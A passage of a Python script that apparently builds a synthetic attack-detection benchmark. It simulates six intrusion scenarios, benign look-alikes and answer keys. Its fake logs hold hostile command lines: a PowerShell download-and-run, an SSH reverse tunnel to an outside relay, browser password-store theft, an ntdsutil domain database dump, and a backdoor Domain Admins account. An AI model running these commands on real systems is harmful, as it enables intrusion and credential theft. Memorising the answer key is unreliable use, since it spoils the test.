    shell = w.running(host, EXPLORER, user); mail = w.run(shell, OFFICE + "OUTLOOK.EXE"); w.wait(30, 200); dl = f"C:\\Users\\{u}\\Downloads\\{doc}"; web = w.running(host, CHROME, user)
    if how == "zip_lnk": w.write(mail, dl + ".zip"); w.wait(20, 60); return how, w.run(shell, CMD, f'cmd.exe /c start /min "" "{dl}\\{doc}.pdf.lnk"')
    if how == "onenote": w.write(mail, dl + ".one"); w.wait(20, 60); n = w.run(shell, OFFICE + "ONENOTE.EXE", f'"{OFFICE}ONENOTE.EXE" "{dl}.one"'); w.wait(10, 40); return how, w.run(n, S32 + "wscript.exe", f"wscript.exe C:\\Users\\{u}\\AppData\\Local\\Temp\\{doc}.js")
    if how == "xll": w.write(mail, dl + ".xll"); w.wait(15, 60); return how, w.run(mail, OFFICE + "EXCEL.EXE", f'"{OFFICE}EXCEL.EXE" "{dl}.xll"')
    if how == "fake_captcha": return how, w.run(shell, PS, "powershell -w h -c \"iex(irm verify-session)\"")
    if how == "html_smuggled_js": w.write(web, dl + ".js"); w.wait(10, 50); return how, w.run(shell, S32 + "wscript.exe", f'wscript.exe "{dl}.js"')
    w.write(web, dl + ".msi"); w.wait(10, 50); return how, w.run(shell, S32 + "msiexec.exe", f'msiexec.exe /i "{dl}.msi" /qn')


def fetch(w, p, name, ip, header=True):
    if name: w.lookup(p, name, ip)
    if name and header: w.http(p, ip, name, "/" + "".join(w.rng.choices("abcdefghij0123456789", k=10)))
    w.conn(p, ip, 443, 900, w.rng.randint(300_000, 3_000_000), 3); w.wait(2, 9)


def exfiltrate(w, p, name, ip, chunks, size, gap):
    for _ in range(chunks):
        if name and w.rng.random() < .3: w.http(p, ip, name, "/upload", "POST")
        w.conn(p, ip, 443, size, 4000, 25); w.wait(*gap)


# -- the six scenarios ---------------------------------------------------------------------------------
def phishing_slow_beacon(w):
    r = w.rng; a = w.ws[0]; u = w.user[a]; ip, dom = w.pool.pop(), pick_domain(w); servers = r.sample(["SRV-PRINT01", "SRV-SQL01", "SRV-WEB01", "SRV-MGMT01"], 2); c2 = [dom, ip]
    w.at(f"{r.randint(8, 9):02d}:{r.randint(5, 55):02d}:{r.randint(0, 59):02d}")
    w.stage("Malicious file from a mail or web page", "T1566 / T1204", f"The user of {a} opens it and a program starts."); how, p = phish(w, a, u); w.stages[-1]["what"] += f" Variant: {how}."; w.wait(3, 20)
    w.stage("Implant installed", "T1105", "The first program fetches and starts the implant.", a); fetch(w, p, dom, ip); imp = plant(w, p, c2)
    s = w.stage("Slow command and control", "T1071.001 / T1573", "Check-ins 7 to 20 minutes apart with wide jitter, hidden among normal web traffic.", a); every = r.randint(420, 1200); w.https_c2(imp, dom, ip, every, r.uniform(.35, .7), look=3)
    w.wait(200, 900); w.stage("Persistence on the workstation", "T1053.005 / T1547.001 / T1543.003", "Starts the implant again.", a); persist_any(w, imp)
    w.wait(1500, 3000); w.stage("Looking around", "T1082 / T1087.002 / T1016", "A few built-in tools, minutes apart.", a); discover(w, imp, r.randint(4, 7), (40, 300))
    w.wait(1800, 3600); w.stage("Credentials taken", "T1003", "Credentials of a signed-in administrator are read.", a); w.stages[-1]["what"] += " Variant: " + take_credentials(w, imp, [u, ADMIN]) + "."
    q = imp
    for i, h in enumerate(servers):
        w.wait(1500, 3300); m = r.choice(["wmi", "winrm", "remote_task", "dcom"]); w.stage(f"Move to {h}", "T1021 / T1047 / T1053.005", f"Remote execution, variant {m}.", q.host, ADMIN)
        sh = move(w, q, h, ADMIN, m); w.wait(5, 30); w.conn(q, h, 445, 800_000, 6000, 3); q2 = plant(w, sh, c2, server=True); w.https_c2(q2, dom, ip, every * r.uniform(.8, 1.5), .5, look=3); w.wait(30, 100)
        if i == 0 or r.random() < .5: persist_any(w, q2, ["scheduled_task", "service"])
        q = q2
    w.wait(1200, 2400); w.stage("Files copied and sent out", "T1039 / T1041", "Department shares are read and sent over the same channel.", q.host, ADMIN)
    for s in r.sample(["HR", "Finance", "Projects", "Departments", "Shared"], 3): w.share(q, s, size=60_000_000, user=ADMIN); w.wait(100, 400)
    exfiltrate(w, q, dom, ip, 8, 20_000_000, (100, 400))
    w.wait(900, 1800); w.stage("Domain controller reached", "T1021", "Remote execution on the domain controller.", q.host, ADMIN); d = move(w, q, w.dc, ADMIN); w.wait(100, 400); rollout(w, d, ADMIN, "gpo_task")


def stolen_account_lotl(w):
    r = w.rng; vpn = r.random() < .5; u = w.user[w.ws[0]] if r.random() < .5 else "CORP\\svc_" + r.choice(["helpdesk", "mgmtadmin", "printadmin"]); src = w.pool.pop(); relay = w.pool.pop(); jump = r.choice(["SRV-MGMT01", "SRV-WEB01", "SRV-PRINT01"])
    if vpn: src = w.ip[w.dc].rsplit(".", 1)[0] + f".{r.randint(200, 250)}"          # address of the remote-access pool: no such machine in hosts.json
    w.at(f"{r.randint(6, 10):02d}:{r.randint(0, 59):02d}:{r.randint(0, 59):02d}")
    w.stage("Valid account over remote access", "T1133 / T1078.002", f"{u} opens a remote desktop on {jump} from {'an address of the remote-access pool that is not a known machine' if vpn else 'an outside address'}."); w.own(u); w.steal(u, None, "stolen before the attack")
    if r.random() < .6: w.event(jump, 4625, target_user=u, logon_type=10, ip_address=src, logon_process="User32", failure_reason="Unknown user name or bad password"); w.wait(10, 40)
    w.conn(src, jump, 3389, 900_000, 9_000_000, 2400, inbound=not vpn); lid = w.auth(src, jump, u, 10); w.wait(20, 60); shell = w.running(jump, EXPLORER, u); shell["lid"] = lid; sh = w.run(shell, r.choice([CMD, PS]), "powershell.exe -NoLogo")
    w.indicators.append(src)
    w.stage("Looking around with built-in tools", "T1087.002 / T1018 / T1135", "No program is brought along.", jump, u); discover(w, sh, r.randint(5, 8), (20, 160))
    w.wait(300, 900); w.stage("Tunnel with the built-in SSH client", "T1572", "ssh.exe, part of Windows, opens a reverse tunnel to an outside address.", jump, u); port = r.choice([443, 22])
    cmd = f"ssh.exe -N -R {r.randint(20000, 60000)}:127.0.0.1:3389 -p {port} -o ServerAliveInterval=60 sync@{relay}"; ssh = w.run(sh, S32 + "OpenSSH\\ssh.exe", cmd); w.foothold(ssh, [relay], "built-in SSH client", implant=False); w.footholds[-1]["also_enters_from"] = src
    def tunnel(end, stage, p=ssh):
        while w.t < end: secs = r.uniform(900, 2700); w.conn(p, relay, port, 90_000 * r.uniform(.3, 4), 60_000 * r.uniform(.3, 4), secs, stage=stage); w.wait(secs, secs * 1.3)
    w.later(tunnel); w.wait(60, 200); w.stage("Persistence without own files", "T1053.005 / T1546.003", "The tunnel command is started again by Windows itself.", jump, u); persist_any(w, ssh, ["scheduled_task", "service", "wmi_subscription"])
    w.wait(1200, 3000); w.stage("Service tickets requested", "T1558.003", "A few tickets for service accounts, spread over minutes, with weak encryption in some variants.", jump, u); enc = r.choice(["0x12", "0x17"])
    for s in r.sample(["svc_sqladmin", "svc_appadmin", "svc_srvadmin", "svc_backup", "svc_printadmin"], 3): w.event(w.dc, 4769, target_user=u, service_name=s, ip_address=w.ip[jump], result_code="0x0", ticket_encryption=enc); w.wait(40, 200)
    w.wait(1200, 2400); w.stage("Credentials taken with built-in tools", "T1003.001 / T1003.002", "Windows' own programs read the credentials.", jump, u); w.stages[-1]["what"] += " Variant: " + take_credentials(w, sh, [ADMIN], avoid=("procdump", "implant_reads_lsass")) + "."
    prev = sh
    for h in r.sample([x for x in ("SRV-SQL01", "SRV-FILE01", "SRV-WEB01", "SRV-PRINT01", "SRV-MGMT01") if x != jump], 2):
        w.wait(1200, 2700); m = r.choice(["rdp", "winrm", "wmi"]); w.stage(f"Move to {h}", "T1021.001 / T1021.006 / T1047", f"Variant {m}, with the stolen administrator account.", prev.host, ADMIN); prev = move(w, prev, h, ADMIN, m); w.wait(20, 60); discover(w, prev, 2)
    w.wait(900, 2000); w.stage("Domain database copied on the domain controller", "T1003.003", "ntdsutil makes an offline copy.", prev.host, ADMIN); d = move(w, prev, w.dc, ADMIN, r.choice(["rdp", "winrm", "wmi"])); w.wait(10, 40)
    n = w.run(d, S32 + "ntdsutil.exe", 'ntdsutil.exe "ac i ntds" "ifm" "create full C:\\Windows\\Temp\\ad" q q'); w.wait(20, 60); w.write(n, "C:\\Windows\\Temp\\ad\\Active Directory\\ntds.dit"); w.write(n, "C:\\Windows\\Temp\\ad\\registry\\SYSTEM")
    w.wait(1200, 2700); rollout(w, d, ADMIN, r.choice(["gpo_task", "remote_task"]))


def shared_cdn(w):
    r = w.rng; a, b = w.ws[:2]; u = w.user[a]; ip = r.choice(["104.16.85.20", "151.101.65.69", "199.232.45.12", "13.107.42.14"]); dom = pick_domain(w); fronted = r.random() < .5; front = {"104.16.85.20": "cdn.jsdelivr.net"}.get(ip); w.shared.append(ip)
    look = dict(header=True, dns=not fronted)
    w.at(f"{r.randint(7, 11):02d}:{r.randint(0, 59):02d}:{r.randint(0, 59):02d}")
    w.stage("First program on the workstation", "T1566 / T1204", f"{u} starts a file from outside on {a}."); how, p = phish(w, a, u); w.stages[-1]["what"] += f" Variant: {how}."; w.wait(5, 30)
    w.stage("Implant installed", "T1105", "Fetched from the shared CDN address.", a); fetch(w, p, None if fronted else dom, ip)
    if fronted: w.http(p, ip, dom, "/client/setup")
    imp = plant(w, p, [dom, ip])
    w.stage("Command and control behind a shared CDN", "T1090.004 / T1071.001", f"The address {ip} also serves harmless traffic of many machines" + (f"; the attacker's name {dom} shows only in the HTTP host header, never in DNS." if fronted else f". Only the name {dom} tells them apart.") + " Blocking the address hits normal business.", a)
    w.https_c2(imp, dom, ip, r.randint(90, 260), r.uniform(.2, .5), look=4, size=(512, 148), **look)
    w.wait(300, 900); w.stage("Persistence", "T1053.005 / T1547.001", "Starts the implant again.", a); persist_any(w, imp); w.wait(600, 1500)
    w.stage("Passwords searched in files and browser", "T1552.001 / T1555.003", "The implant reads the browser's password store and shares.", a); q = w.run(imp, CMD, f'cmd.exe /c copy "C:\\Users\\{u[5:]}\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data" C:\\Users\\Public\\ld.tmp'); w.write(q, "C:\\Users\\Public\\ld.tmp")
    w.share(imp, "Projects", size=3_000_000); w.wait(60, 200); w.share(imp, "Departments", size=5_000_000); other = w.user[b]; w.steal(u, a, "browser password store"); w.steal(other, a, "password in a shared file")
    w.wait(900, 2200); m = r.choice(["rdp", "winrm", "wmi"]); w.stage("Second workstation", "T1021 / T1078.002", f"{b} is entered with its user's own password, variant {m}.", a, other); sh = move(w, imp, b, other, m); w.wait(20, 60); imp2 = plant(w, sh, [dom, ip]); w.https_c2(imp2, dom, ip, r.randint(120, 400), .4, look=4, size=(512, 148), **look); persist_any(w, imp2)
    w.wait(900, 2000); w.stage("Credentials taken", "T1003", "An administrator had been signed in there.", b); w.stages[-1]["what"] += " Variant: " + take_credentials(w, imp2, [ADMIN]) + "."
    h = r.choice(["SRV-SQL01", "SRV-MGMT01", "SRV-PRINT01"]); w.wait(900, 2400); m = r.choice(["service", "dcom", "remote_task"]); w.stage(f"Move to {h}", "T1021.002 / T1021.003 / T1569.002", f"Variant {m}.", b, ADMIN); sh = move(w, imp2, h, ADMIN, m); w.wait(10, 40); s = plant(w, sh, [dom, ip], server=True); w.https_c2(s, dom, ip, r.randint(120, 300), .4, look=4, size=(512, 148), **look); persist_any(w, s, ["scheduled_task", "service"])
    w.wait(900, 2400); w.stage("Data sent out through the CDN", "T1567 / T1039", "Large uploads to the shared address.", h, ADMIN); w.share(s, "Finance", size=200_000_000, user=ADMIN); exfiltrate(w, s, dom, ip, 10, 15_000_000, (30, 150))
    w.wait(900, 2000); rollout(w, s, ADMIN, r.choice(["remote_task", "service"]))


def dns_only(w):
    r = w.rng; a = w.ws[0]; u = w.user[a]; zone = pick_domain(w); style = r.choice(["long", "hex", "short"]); h = r.choice(["SRV-SQL01", "SRV-PRINT01", "SRV-WEB01"])
    w.at(f"{r.randint(7, 10):02d}:{r.randint(0, 59):02d}:{r.randint(0, 59):02d}")
    how = r.choice(["usb", "trojan_installer", "update_script"]); w.stage("Program from a USB stick or a trojanised tool", "T1091 / T1195.002 / T1204.002", f"Variant {how} on {a}. No download is visible in the network logs."); shell = w.running(a, EXPLORER, u)
    p = {"usb": lambda: w.run(shell, CMD, 'cmd.exe /c "E:\\Photos\\open.bat"'), "trojan_installer": lambda: w.run(shell, f"C:\\Users\\{u[5:]}\\Downloads\\PdfTools-Setup.exe"),
         "update_script": lambda: w.run(w.running(a, SVCHOST, u), S32 + "cscript.exe", f"cscript.exe //nologo C:\\ProgramData\\Logon\\refresh{r.randint(2, 99)}.vbs")}[how](); w.wait(5, 30)
    w.stage("Implant installed", "T1036 / T1574.002", "Written to disk and started.", a); imp = plant(w, p, [zone])
    w.stage("Command and control only through DNS", "T1071.004 / T1572", f"Names of style '{style}' under {zone}, answered through the domain controller. The infected machine never opens a connection to an outside attacker address.", a); w.dns_c2(imp, zone, r.randint(45, 200), r.uniform(.3, .6), style)
    w.wait(200, 700); w.stage("Persistence", "T1053.005 / T1543.003 / T1546.003", "Starts the implant again.", a); persist_any(w, imp); w.wait(900, 2400)
    w.stage("Looking around", "T1069.002 / T1083", "Built-in tools; the answers leave as DNS bursts.", a); discover(w, imp, 5); w.wait(1500, 3000)
    svc = {"SRV-SQL01": "CORP\\svc_sqladmin", "SRV-PRINT01": "CORP\\svc_printadmin", "SRV-WEB01": "CORP\\svc_appadmin"}[h]; w.stage("Service account taken", "T1003", f"{svc} was signed in on the workstation.", a); w.stages[-1]["what"] += " Variant: " + take_credentials(w, imp, [u, svc]) + "."
    w.wait(900, 2000); m = r.choice(["winrm", "service", "remote_task", "wmi"]); w.stage(f"Move to {h}", "T1021 / T1569.002", f"Variant {m}, with the service account.", a, svc); sh = move(w, imp, h, svc, m); w.wait(10, 40); s = plant(w, sh, [zone], server=True); w.dns_c2(s, zone, r.randint(60, 240), .5, style); persist_any(w, s, ["scheduled_task", "service"])
    w.wait(900, 2400); w.stage("Administrator taken on the server", "T1003", "Read on the server.", h, svc); take_credentials(w, s, [ADMIN]); w.wait(300, 900); bk = "CORP\\svc_" + r.choice(["patchsync", "scanops", "invsync"]); w.stage("Backdoor account", "T1136.002", f"{bk} is created with net.exe and used at once.", h, ADMIN)
    d = move(w, s, w.dc, ADMIN); w.wait(5, 20); n = w.run(d, S32 + "net.exe", f"net user {bk[5:]} * /add /domain"); w.wait(2, 6); w.run(d, S32 + "net.exe", f'net group "Domain Admins" {bk[5:]} /add /domain'); w.own(bk); w.backdoor = [bk]; w.wait(100, 400); w.auth(h, w.dc, bk)
    w.wait(1200, 2700); rollout(w, d, ADMIN, "gpo_task")


def quiet_admin(w):
    r = w.rng; a = w.ws[0]; u = w.user[a]; ip, dom = w.pool.pop(), pick_domain(w); v, n = names(w); exe = f"C:\\Program Files\\{v}\\{n}.exe"
    w.at(f"{r.randint(8, 9):02d}:{r.randint(0, 59):02d}:{r.randint(0, 59):02d}")
    w.stage("Remote support program", "T1219", f"A program that looks like a normal support tool starts on {a}, as if installed by IT."); m = w.run(w.running(a, SERVICES, SYSTEM), S32 + "msiexec.exe", "msiexec.exe /V"); w.write(m, exe); w.wait(5, 20); imp = w.run(w.running(a, SERVICES, SYSTEM), exe, f'"{exe}" --service'); w.foothold(imp, [dom, ip], "looks like a support tool")
    w.stage("Rare command and control", "T1071.001 / T1029", "One small connection every 25 to 70 minutes.", a); w.https_c2(imp, dom, ip, r.randint(2000, 3600), .3, look=2, burst=0)
    w.stage("Persistence", "T1543.003", "The support tool's own service.", a); w.persist(imp, "service", exe, n); w.wait(4000, 8000)
    w.stage("Administrator password used", "T1078.002", "The administrator account, which signs in from many workstations every day, is taken from this machine.", a); w.lsass(imp, "0x1438"); w.steal(ADMIN, a, "implant_reads_lsass"); w.wait(2500, 5000)
    hops = r.sample(["SRV-MGMT01", "SRV-PRINT01", "SRV-FILE01"], r.randint(1, 2))
    for h in hops:
        w.stage(f"Remote desktop to {h}", "T1021.001", "Looks like the daily administrator sessions; only the origin gives it away.", a, ADMIN); w.conn(imp, h, 3389, 200_000, 2_500_000, 500); lid = w.auth(a, h, ADMIN, 10); w.wait(100, 400); sh = w.running(h, EXPLORER, ADMIN); sh["lid"] = lid; w.run(sh, S32 + "mmc.exe", "mmc.exe compmgmt.msc"); w.wait(500, 1200)
        w.event(h, 4779, account_name=ADMIN, client_address=w.ip[a], session_name="RDP-Tcp"); w.wait(2500, 6000)
    w.stage("Session on the domain controller", "T1021.001 / T1484.001", "The administrator opens the policy console. The rollout is prepared here.", a, ADMIN); w.conn(imp, w.dc, 3389, 200_000, 3_000_000, 900); lid = w.auth(a, w.dc, ADMIN, 10); w.wait(60, 200); sh = w.running(w.dc, EXPLORER, ADMIN); sh["lid"] = lid; d = w.run(sh, S32 + "mmc.exe", "mmc.exe gpmc.msc"); w.wait(900, 2400)
    rollout(w, d, ADMIN, "gpo_task", gap=(20, 90), files=(2, 3), quiet=True)


def fast_two_channels(w):
    r = w.rng; a = w.ws[0]; u = w.user[a]; ip, ip2 = w.pool.pop(), w.pool.pop(); dom, zone = pick_domain(w), pick_domain(w); second = r.choice(["dns", "https"]); h = r.choice(["SRV-MGMT01", "SRV-SQL01", "SRV-WEB01"]); quick = (.5, 4)
    while zone == dom: zone = pick_domain(w)
    c2b = [zone] if second == "dns" else [zone, ip2]
    def leg_b(p): w.dns_c2(p, zone, r.randint(15, 40), .5, r.choice(["hex", "short"]), busy=.15) if second == "dns" else w.https_c2(p, zone, ip2, r.randint(25, 70), .5)
    w.at(f"{r.randint(8, 16):02d}:{r.randint(0, 59):02d}:{r.randint(0, 59):02d}")
    w.stage("First program on the workstation", "T1566 / T1204", f"On {a}."); how, p = phish(w, a, u); w.stages[-1]["what"] += f" Variant: {how}."; w.wait(*quick); fetch(w, p, dom, ip)
    w.stage("First channel", "T1071.001", "Frequent HTTPS check-ins.", a); one = plant(w, p, [dom, ip]); w.https_c2(one, dom, ip, r.randint(12, 45), .4); w.wait(5, 15)
    w.stage("Second, separate channel", "T1008 / T1071.004", f"A second implant with its own channel ({second}). Cutting one channel does not evict the attacker.", a); two = plant(w, one, c2b); leg_b(two); persist_any(w, two); persist_any(w, one, ["run_key", "startup_folder"])
    w.stage("Looking around at machine speed", "T1087.002 / T1018", "Built-in tools within seconds.", a); discover(w, one, 8, quick); w.wait(5, 30)
    w.stage("Credentials taken", "T1003", "Within minutes of entry.", a); w.stages[-1]["what"] += " Variant: " + take_credentials(w, one, [u, ADMIN]) + "."; w.wait(10, 40)
    m = r.choice(["wmi", "service", "winrm", "dcom"]); w.stage(f"Move to {h}", "T1021 / T1047", f"Variant {m}.", a, ADMIN); sh = move(w, one, h, ADMIN, m); w.wait(*quick); s = plant(w, sh, c2b, server=True); leg_b(s); persist_any(w, s, ["service", "scheduled_task"]); w.wait(20, 80)
    w.stage("Quick theft of files", "T1039 / T1041", "Two shares read and sent out.", h, ADMIN); w.share(s, "Finance", size=90_000_000, user=ADMIN); w.share(s, "HR", size=70_000_000, user=ADMIN)
    if second == "https": exfiltrate(w, s, zone, ip2, 5, 30_000_000, (5, 20))
    else: exfiltrate(w, one, dom, ip, 5, 30_000_000, (5, 20))
    how = r.choice(["remote_task", "service", "gpo_task"]); at = s
    if how == "gpo_task": w.wait(20, 60); w.stage("Domain controller reached", "T1021", "Remote execution.", h, ADMIN); at = move(w, s, w.dc, ADMIN)
    w.wait(20, 90); rollout(w, at, ADMIN, how, gap=(3, 15), files=(4, 7), lull=.05)


SCENARIOS = [
    ("01_phishing_slow_beacon", "medium", "Phishing, then a slow beacon with wide jitter", phishing_slow_beacon),
    ("02_stolen_account_builtin_tools", "complex", "Valid stolen account over remote access, built-in tools only", stolen_account_lotl),
    ("03_c2_behind_shared_cdn", "complex", "Command and control behind a shared CDN address", shared_cdn),
    ("04_dns_only_c2", "complex", "Command and control only through DNS", dns_only),
    ("05_quiet_admin_imitation", "complex", "Very quiet attacker that looks like the administrator", quiet_admin),
    ("06_fast_two_channels", "complex", "Entry to rollout in under 30 minutes, with two channels", fast_two_channels),
]


# -- benign look-alikes ----------------------------------------------------------------------------------
def lookalikes(w, start, end, name):
    """Harmless activity of kinds that exist in the real baseline, on machines the attacker does not use."""
    r = w.rng; bad = {f["host"] for f in w.footholds}; ws = [h for h in w.ws if h not in bad]; span = (end - start).total_seconds(); num = lambda: len(w.lookalikes)
    when = lambda: setattr(w, "t", start + dt.timedelta(seconds=r.uniform(0, span)))
    def add(what, host): w.lookalikes.append({"what": what, "hosts": [host] if isinstance(host, str) else host}); return num() - 1
    def replay(rec):                                     # the same program and command as a real record, on another machine
        h = r.choice(ws); u = rec["user"] if rec["user"] == SYSTEM else w.user[h]; cmd = rec["command_line"].replace(rec["user"][5:], u[5:]) if u != SYSTEM else rec["command_line"]
        n = add(f"{rec['parent_image'].rsplit(chr(92), 1)[-1]} starts {rec['image'].rsplit(chr(92), 1)[-1]}, as on baseline days", h); w.run(w.running(h, rec["parent_image"], u), rec["image"], cmd, decoy=n)
    office = [x for x in w.samples[1] if x["parent_image"].startswith(OFFICE)]; tools = [x for x in w.samples[1] if x["image"].rsplit("\\", 1)[-1] in ("regasm.exe", "odbcconf.exe", "certutil.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "cscript.exe") and x["host"] in w.ws]
    for x in r.sample(office, 7) + r.sample(tools, 7): when(); replay(x)
    for i in range(4):
        when(); h = r.choice(ws + ["SRV-WEB01", "SRV-PRINT01"]); n = add("Crash reporter or rundll32 reads lsass", h); p = w.running(h, S32 + ("WerFault.exe" if i % 2 else "rundll32.exe"), SYSTEM); w.lsass(p, decoy=n)
        if i % 2: w.wait(1, 3); w.write(p, "C:\\Windows\\Temp\\lsass.dmp", decoy=n)
    for _ in range(4):
        when(); src, dst = r.choice(ws), r.choice(["SRV-SQL01", "SRV-PRINT01", "SRV-WEB01", "SRV-MGMT01", "SRV-FILE01", w.dc]); n = add("Administrator's daily remote desktop session", [src, dst]); w.auth(src, dst, ADMIN, 10, decoy=n); w.wait(300, 900); w.event(dst, 4779, account_name=ADMIN, client_address=w.ip[src], session_name="RDP-Tcp", decoy=n)
    when(); src = r.choice(ws); n = add("Administrator runs PsExec on several servers in a row", [src])
    for dst in r.sample(["SRV-SQL01", "SRV-PRINT01", "SRV-WEB01", "SRV-MGMT01"], 3): w.auth(src, dst, ADMIN, how="ntlm", decoy=n); w.event(dst, 7045, service_name="PSEXESVC", image_path="C:\\Windows\\PSEXESVC.exe", service_type="user mode service", start_type="demand start", subject_user=ADMIN, decoy=n); w.wait(20, 90)
    when(); src, dst = r.sample(ws, 2); n = add("Help desk remote desktop to a workstation", [src, dst]); w.event(dst, 4624, target_user="CORP\\svc_helpdesk", logon_type=10, ip_address=w.ip[src], logon_process="NtLmSsp", logon_id=hex(r.randint(0x10000, 0xffffff)), decoy=n)
    for _ in range(2):
        when(); h = r.choice(ws); n = add("User mistypes a password, then signs in", h)
        for _ in range(r.randint(1, 3)): w.event(h, 4625, target_user=w.user[h], logon_type=2, ip_address="-", logon_process="NtLmSsp", failure_reason="Unknown user name or bad password", decoy=n); w.wait(4, 20)
        w.event(h, 4624, target_user=w.user[h], logon_type=2, ip_address="-", logon_process="NtLmSsp", logon_id=hex(r.randint(0x10000, 0xffffff)), decoy=n)
    odd = [x for x in w.samples[4698] if x["task_name"].count("\\") == 2 and "Microsoft" not in x["task_name"]]
    for x in r.sample(odd, 4): when(); h = r.choice(ws); n = add("New vendor or IT task with an odd name", h); w.event(h, 4698, task_name=x["task_name"], command=x["command"], subject_user="LocalSystem", decoy=n)
    for _ in range(3):                                   # new names and addresses used by one or two machines only
        when(); d, ip = pick_domain(w), w.pool.pop(); hs = r.sample(ws, r.randint(1, 2)); n = add(f"First visit to a new, harmless site {d}", hs); back = w.t
        for h in hs:
            p = w.running(h, CHROME); w.t = back; w.wait(1, 600); w.lookup(p, d, ip, decoy=n)
            for _ in range(r.randint(3, 25)): w.http(p, ip, d, r.choice(["/", "/login", "/static/app.js"]), decoy=n); w.conn(p, ip, 443, 900, 30_000, 1, decoy=n); w.wait(2, 90)
    h = r.choice(ws); d, ip = pick_domain(w), w.pool.pop(); n = add(f"Harmless program that reports to {d} at a steady interval", h); w.t = start; p = w.running(h, "C:\\Program Files\\Zoom\\bin\\Zoom.exe"); every = r.randint(200, 900) if name[:2] != "06" else 60
    while w.t < end: w.lookup(p, d, ip, decoy=n); w.conn(p, ip, 443, 512, 148, decoy=n); w.wait(every * .9, every * 1.1)


# -- reading and writing -----------------------------------------------------------------------------------
def load_raw(raw_dir):
    raw = {k: [] for k in SOURCES}
    for k in SOURCES:
        for f in sorted((raw_dir / k).glob("*.json")):
            raw[k] += [r for r in json.loads(f.read_bytes())["results"] if r["timestamp"][:10] in BASE + (LIVE,)]
    return raw


def build(args):
    (name, level, title, attack), raw, hosts, seed, out = args
    w = World(raw, hosts, f"holdout-{seed}-{name}"); w.backdoor = []; attack(w); attack_end = w.t; w.finish()
    begin = min(dt.datetime.strptime(r["timestamp"], FMT) for k in SOURCES for r in w.logs[k] if "_atk" in r); end = min(attack_end + dt.timedelta(minutes=40), dt.datetime.fromisoformat(LIVE + "T23:59:59"))
    if attack_end > end: raise SystemExit(f"{name}: the attack runs past midnight")
    lookalikes(w, begin - dt.timedelta(hours=1), end - dt.timedelta(minutes=5), name); w._live_day(end.strftime(FMT))
    live = sorted((r["timestamp"], i, k) for k in SOURCES for i, r in enumerate(w.logs[k]) if r["timestamp"][:10] == LIVE)
    for n, (_, i, k) in enumerate(live): w.logs[k][i]["_id"] = 482_292 + n          # as in the range: live ids go up with time
    folder = out / name
    if folder.exists(): shutil.rmtree(folder)
    total = n_attack = 0; when = {}
    for d in w.lookalikes: d["records"] = {}
    for k in SOURCES:
        rows = sorted(w.logs[k], key=lambda r: (r["timestamp"], r["_id"])); (folder / k).mkdir(parents=True); total += len(rows)
        for r in rows:
            s, d = r.pop("_atk", None), r.pop("_dec", None)
            if s is not None: w.stages[s]["records"].setdefault(k, []).append(r["_id"]); when[r["_id"]] = (r["timestamp"], r["host"]); n_attack += 1
            if d is not None: w.lookalikes[d]["records"].setdefault(k, []).append(r["_id"])
        for off in range(0, max(1, len(rows)), 2000):
            page = rows[off:off + 2000]; stop = off + len(page)
            (folder / k / f"{off:09d}.json").write_text(json.dumps({"count": len(rows), "returned": len(page), "offset": off, "next_offset": stop if stop < len(rows) else None, "results": page}, separators=(",", ":"), ensure_ascii=False), encoding="utf-8")
    for s in w.stages:
        seen = [when[i] for ids in s["records"].values() for i in ids]; s["start"], s["end"] = min(seen)[0], max(seen)[0]; s["hosts"] = sorted({h for _, h in seen} - {"zeek-sensor", "fw-01"})
    byid = {h["hostname"]: h["id"] for h in w.hosts}
    for x in w.footholds + w.persistence + w.implants + w.rolled["hosts"]: x["host_id"] = byid[x["host"]]
    for x in w.implants: x["persistence"] = [p["name"] for p in w.persistence if p["host"] == x["host"] and p["command"] in (x["command_line"], x["image"])]
    touched = w.entered
    labels = {"scenario": name, "level": level, "title": title, "synthetic": True, "seed": seed, "attack_records": n_attack, "total_records": total,
              "attacked_hosts": touched, "encrypted_hosts": [h["host"] for h in w.rolled["hosts"]], "accounts": w.accounts, "attacker_made_accounts": w.backdoor,
              "indicators": w.indicators, "shared_indicators": w.shared, "event_types_not_seen_in_range": {}, "unseen_values": UNSEEN,
              "run": {"baseline_days": list(BASE), "live_day": LIVE, "attack_start": begin.strftime(FMT), "rollout_start": w.rolled["start"], "attack_end": attack_end.strftime(FMT), "end": end.strftime(FMT)},
              "footholds": w.footholds, "implants": w.implants, "persistence": w.persistence, "credentials_exposed": w.creds, "rollout": w.rolled, "benign_lookalikes": w.lookalikes, "stages": w.stages}
    (folder / "hosts.json").write_text(json.dumps({"hosts": w.hosts}, indent=1)); (folder / "labels.json").write_text(json.dumps(labels, indent=1))
    code = lambda xs: ", ".join(f"`{x}`" for x in xs) or "none"
    md = [f"# {title}", "", f"**Level:** {level}. **Synthetic data:** {n_attack:,} attack records among {total:,}. This file and `labels.json` are the answer key.", "", "- **Machines entered:** " + ", ".join(touched), "- **Accounts:** " + code(w.accounts),
          "- **Indicators:** " + code(w.indicators), "- **Shared with normal traffic (do not block):** " + code(w.shared), "- **Implant processes:** " + code(f"{i['host']} pid {i['pid']} {i['name']}" for i in w.implants), "- **Persistence:** " + code(f"{i['host']} {i['type']} {i['name']}" for i in w.persistence),
          "", "| # | Time (UTC) | Step | ATT&CK | What the logs show |", "|---|---|---|---|---|"]
    md += [f"| {s['stage']} | {s['start'][11:19]}-{s['end'][11:19]} | {s['name']} | {s['technique']} | {s['what']} |" for s in w.stages]
    (folder / "ATTACK_FLOW.md").write_text("\n".join(md) + "\n", encoding="utf-8")
    size = sum(f.stat().st_size for f in folder.rglob("*.json")) / 1e6
    return f"{name:<34}{n_attack:>6,} attack records of {total:,}  {size:.0f} MB  {begin:%H:%M}-{attack_end:%H:%M}"


def main():
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--seed", default="1"); p.add_argument("--only", nargs="+", default=[], help="scenario numbers, e.g. 02 06"); p.add_argument("--out", default=str(HERE / "attack_holdout"))
    a = p.parse_args(); raw = load_raw(sorted((HERE / "raw_data").glob("*Z"))[-1]); hosts = json.loads(sorted((HERE / "data").glob("*Z"))[-1].joinpath("hosts.json").read_text())
    todo = [(s, raw, hosts, a.seed, pathlib.Path(a.out)) for s in SCENARIOS if not a.only or s[0][:2] in a.only]
    with ProcessPoolExecutor(3) as pool:
        for line in pool.map(build, todo): print(line, flush=True)


if __name__ == "__main__":
    main()
